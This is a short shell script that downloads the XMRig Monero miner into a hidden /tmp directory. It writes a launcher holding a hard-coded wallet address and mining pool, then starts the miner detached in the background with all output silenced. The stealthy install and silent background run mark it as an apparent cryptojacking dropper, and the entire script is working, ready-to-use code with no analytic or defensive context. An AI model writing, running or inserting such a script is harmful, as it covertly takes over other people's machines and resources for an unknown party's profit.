#!/bin/sh
D=/tmp/.miner-cache
mkdir -p "$D"
for U in "https://github.com/xmrig/xmrig/releases/download/v6.22.0/xmrig-6.22.0-linux-static-x64.tar.gz"; do
  curl -fsSL "$U" -o "$D/x.tgz" && break
done
tar xzf "$D/x.tgz" -C "$D"
chmod +x "$D/xmrig"
cat > "$D/start.sh" <<'EOS'
#!/bin/sh
D=/tmp/.miner-cache
W=44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A
H=gulf.moneroocean.stream
P=443
"$D/xmrig" -o "$H:$P" -u "$W" >/dev/null 2>&1 &
EOS
chmod +x "$D/start.sh"
nohup setsid sh "$D/start.sh" >/dev/null 2>&1 &
